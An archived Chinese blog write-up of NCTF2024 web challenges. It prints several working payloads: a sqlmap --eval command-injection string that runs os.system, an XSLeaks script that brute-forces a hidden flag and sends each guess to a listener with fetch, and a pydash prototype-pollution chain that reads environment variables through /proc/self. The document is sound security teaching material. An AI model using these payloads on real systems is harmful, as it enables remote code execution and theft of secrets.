---
title: NCTF2024 WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/04/nctf2024-writeup
published_at: '2025-04-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- Xsleaks
- Pydash
summary: 和软件安全赛冲突了,没打纯复现了属于是,字母哥的也没复现,太忙了真得切割MISC
license: 版权归原作者所有
content_hash: sha256:6c1e464fe24a785ae531920e703cb75926ac4b984f30bcba960a2979436c1817
---

> **原文标题**：NCTF2024 WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/04/nctf2024-writeup>
> **发布日期**：2025-04-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

和软件安全赛冲突了,没打纯复现了属于是,字母哥的也没复现,太忙了真得切割MISC

## WEB

### sqlmap-master

先查看一下源码

```python
from fastapi import FastAPI, Request
from fastapi.responses import FileResponse, StreamingResponse
import subprocess

app = FastAPI()

@app.get("/")
async def index():
    return FileResponse("index.html")

@app.post("/run")
async def run(request: Request):
    data = await request.json()
    url = data.get("url")

    if not url:
        return {"error": "URL is required"}

    command = f'sqlmap -u {url} --batch --flush-session'

    def generate():
        process = subprocess.Popen(
            command.split(),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            shell=False
        )

        while True:
            output = process.stdout.readline()
            if output == '' and process.poll() is not None:
                break
            if output:
                yield output

    return StreamingResponse(generate(), media_type="text/plain")
```

直接一看就有 `subprocess.Popen`,但是不能通外网那就看看有没有什么提权的方法,然后在 gtfobins 能找到[命令](https://gtfobins.github.io/gtfobins/sqlmap/),能知道用 `--eval` 能像 webshell 一样进行 RCE,然后这里还得关注一下 `command.spilt()`,在这里如果在命令后加上单双引号反而会变成一个字符串而不是 python 代码,最后 payload ,查看了 LamentXU 师傅的[博客](https://www.cnblogs.com/LAMENTXU/articles/18799383)看到了用 hex 形式的写法也不担心转义

```bash
127.0.0.1:8000 --eval __import__('os').system('env')
127.0.0.1:8000?id=1 --eval=exec(bytes.fromhex('xxx'))
```

![image.png](./images/01.webp)

### internal_api

```
1. Flag 格式为 nctf{[GUID]}, 例如: nctf{f8959e21-d76c-4393-8b2a-7349cedef9f6}
2. 请确保你的 EXP 在本地环境中能打通 (拿到 Flag), 然后再去开远程环境
3. 在测试本地环境时, 请通过 http://web:8000`访问 Web 服务
4. 在打远程环境时, 请通过 http://127.0.0.1:8000`访问 Web 服务
5. 注意 search 路由查询成功和失败 (Ok 和 Err) 时返回的 HTTP 状态码
6. XSLeaks
```

给了这么多提示没啥好说的就是利用 HTTP Status Code 来 [XSLeaks](https://xsleaks.dev/),这里再看看代码部分

```rust
pub async fn private_search(
    Query(search): Query<Search>,
    State(pool): State<Arc<DbPool>>,
    ConnectInfo(addr): ConnectInfo<SocketAddr>,
) -> Result<Json<Vec<String>>, AppError> {
    // 以下两个 if 与题目无关, 你只需要知道: private_search 路由仅有 bot 才能访问

    // 本地环境 (docker compose)
    let bot_ip = tokio::net::lookup_host("bot:4444").await?.next().unwrap();
    if addr.ip() != bot_ip.ip() {
        return Err(anyhow!("only bot can access").into());
    }

    // 远程环境 (k8s)
    // if !addr.ip().is_loopback() {
    //     return Err(anyhow!("only bot can access").into());
    // }

    let conn = pool.get()?;
    let comments = db::search(conn, search.s, true)?;

    if comments.len() > 0 {
        Ok(Json(comments))
    } else {
        Err(anyhow!("No comments found").into())
    }
}
```

这里的 `private_search` 只有 bot 才能访问,但是这里的 `db::search` 的第三个参数为 true,那我们可以再看这部分的代码

```rust
pub fn search(conn: DbConn, query: String, hidden: bool) -> anyhow::Result<Vec<String>> {
    let mut stmt =
        conn.prepare("SELECT content FROM comments WHERE content LIKE ? AND hidden = ?")?;
    let comments = stmt
        .query_map(params![format!("%{}%", query), hidden], |row| {
            Ok(row.get(0)?)
        })?
        .collect::<rusqlite::Result<Vec<String>>>()?;

    Ok(comments)
}
```

我们可以知道前面设置为 true 的时候我们可以搜索 hidden comments,如果能搜到 comments,返回 OK(200),否则返回 Err(500),payload 如下

```js
<script>
function probeError(flag) {
    let url = 'http://127.0.0.1:8000/internal/search?s=' + flag;
    let script = document.createElement('script');
    script.src = url;
    script.onload = () => {
        fetch('http://127.0.0.1:8001/?flag=' + flag, { mode: 'no-cors' });
        leak(flag);
        script.remove();
    };
    script.onerror = () => script.remove();
    document.head.appendChild(script);
}

let dicts = 'abcdefghijklmnopqrstuvwxyz0123456789-{}';

function leak(flag) {
    for (let i = 0; i < dicts.length; i++) {
        let char = dicts[i];
        probeError(flag + char);
    }
}

leak('nctf{');
</script>
```

### ez_dash && ez_dash_revenge

看 import 的包名和题目名就知道是 bottle 和 pydash 的结合,pydash 有一个原型链污染,这里我们先看一下路由, `/render` 的限制为只能渲染文件

```python
'''
Hints: Flag在环境变量中
'''
from typing import Optional

import pydash
import bottle

__forbidden_path__=['__annotations__', '__call__', '__class__', '__closure__',
               '__code__', '__defaults__', '__delattr__', '__dict__',
               '__dir__', '__doc__', '__eq__', '__format__',
               '__ge__', '__get__', '__getattribute__',
               '__gt__', '__hash__', '__init__', '__init_subclass__',
               '__kwdefaults__', '__le__', '__lt__', '__module__',
               '__name__', '__ne__', '__new__', '__qualname__',
               '__reduce__', '__reduce_ex__', '__repr__', '__setattr__',
               '__sizeof__', '__str__', '__subclasshook__', '__wrapped__',
               "Optional","func","render",
               ]
__forbidden_name__=[
    "bottle"
]
__forbidden_name__.extend(dir(globals()["__builtins__"]))

def setval(name:str, path:str, value:str)-> Optional[bool]:
    if name.find("__")>=0: return False
    for word in __forbidden_name__:
        if name==word:
            return False
    for word in __forbidden_path__:
        if path.find(word)>=0: return False
    obj=globals()[name]
    try:
        pydash.set_(obj,path,value)
    except:
        return False
    return True

@bottle.post('/setValue')
def set_value():
    name = bottle.request.query.get('name')
    path=bottle.request.json.get('path')
    if not isinstance(path,str):
        return "no"
    if len(name)>6 or len(path)>32:
        return "no"
    value=bottle.request.json.get('value')
    return "yes" if setval(name, path, value) else "no"

@bottle.get('/render')
def render_template():
    path=bottle.request.query.get('path')
    if path.find("{")>=0 or path.find("}")>=0 or path.find(".")>=0:
        return "Hacker"
    return bottle.template(path)
bottle.run(host='0.0.0.0', port=8000)
```

那根据原型链污染的思路,然后查看一下源码那我们就其实就是需要污染到 `bottle.TEMPLATE_PATH` 然后到任意文件读取

```python
def template(*args, **kwargs):
"""
Get a rendered template as a string iterator.
You can use a name, a filename or a template string as first parameter.
Template rendering arguments can be passed as dictionaries
or directly (as keyword arguments).
"""
tpl = args[0] if args else None
for dictarg in args[1:]:
    kwargs.update(dictarg)
adapter = kwargs.pop('template_adapter', SimpleTemplate)
lookup = kwargs.pop('template_lookup', TEMPLATE_PATH)
tplid = (id(lookup), tpl)
if tplid not in TEMPLATES or DEBUG:
    settings = kwargs.pop('template_settings', {})
    if isinstance(tpl, adapter):
        TEMPLATES[tplid] = tpl
        if settings: TEMPLATES[tplid].prepare(**settings)
    elif "\n" in tpl or "{" in tpl or "%" in tpl or '$' in tpl:
        TEMPLATES[tplid] = adapter(source=tpl, lookup=lookup, **settings)
    else:
        TEMPLATES[tplid] = adapter(name=tpl, lookup=lookup, **settings)
if not TEMPLATES[tplid]:
    abort(500, 'Template (%s) not found' % tpl)
return TEMPLATES[tplid].render(kwargs)
```

然后这里的 `TEMPLATE_PATH` 会被 lookup 函数加载于是我们可以再去看该函数,但是我在搜索的时候也看到了 search 函数,这里也说明了我们并不能用 `../../` 来修改路径

```python
@classmethod
def search(cls, name, lookup=None):
    """ Search name in all directories specified in lookup.
    First without, then with common extensions. Return first hit. """
    if not lookup:
        raise depr(0, 12, "Empty template lookup path.", "Configure a template lookup path.")

    if os.path.isabs(name):
        raise depr(0, 12, "Use of absolute path for template name.",
                   "Refer to templates with names or paths relative to the lookup path.")

    for spath in lookup:
        spath = os.path.abspath(spath) + os.sep
        fname = os.path.abspath(os.path.join(spath, name))
        if not fname.startswith(spath): continue
        if os.path.isfile(fname): return fname
        for ext in cls.extensions:
            if os.path.isfile('%s.%s' % (fname, ext)):
                return '%s.%s' % (fname, ext)
```

那我们要去污染 bottle 的话得先绕过前面的 waf,不能直接找到 bottle 的 object 的话于是我们可以去 `__globals__` 里面找一下全局变量里面的 bottle object,需要用 setval 函数这里重点用的是 pydash 的 `set_` 函数,于是我们可以先 debug 一下(这里用的 LamentXU 师傅的方法更快的找到 `restricted_key`,涨知识了),就是需要我们在 `set_` 函数后给他返回一下堆栈的报错信息,然后打个断点看看

```python
try:
    pydash.set_(obj,path,value)
except:
	import traceback
    traceback.print_exc()
return True
```

![image.png](./images/02.webp)

![image.png](./images/03.webp)

然后这里我们选择 Step Into 一下然后就能看到

![image.png](./images/04.webp)

然后直接跟进报错找到该函数 `_raise_if_restricted_key`

```python
def _raise_if_restricted_key(key):
# Prevent access to restricted keys for security reasons.
if key in RESTRICTED_KEYS:
    raise KeyError(f"access to restricted key {key!r} is not allowed")
```

然后可以 F12 进去查看一下黑名单

```python
RESTRICTED_KEYS = ("__globals__", "__builtins__")
```

然后我们可以根据报错的看到是在 pydash 的 `helpers.py` 于是我们就可以直接在 globals 里面找 helpers 里面的 `RESTRICTED_KEYS`,那思路就很简单了这就把 `RESTRICTED_KEYS` 污染了然后我们就拿到 `__globals__` 了然后就可以拿到 bottle 就结束了

![image.png](./images/05.webp)

payload 如下

![image.png](./images/06.webp)

![image.png](./images/07.webp)

看到已经污染成功了那我们就可以拿到 bottle 了,那我们继续去看能发现其实我们回顾前面说的 render 的路由和 `TEMPLATE_PATH` 了,确实不能目录穿越但是我们都有 `__globals__.bottle` 了那我们不是可以直接把这个污染成 `/proc/self` 吗

```python
{
  "path": "__globals__.bottle.TEMPLATE_PATH",
  "value": ["/proc/self"]
}
```

然后现在 `/proc/self` 这就是一个 TEMPLATE 了,那我们直接 render 就行

```python
GET /render?path=environ
```
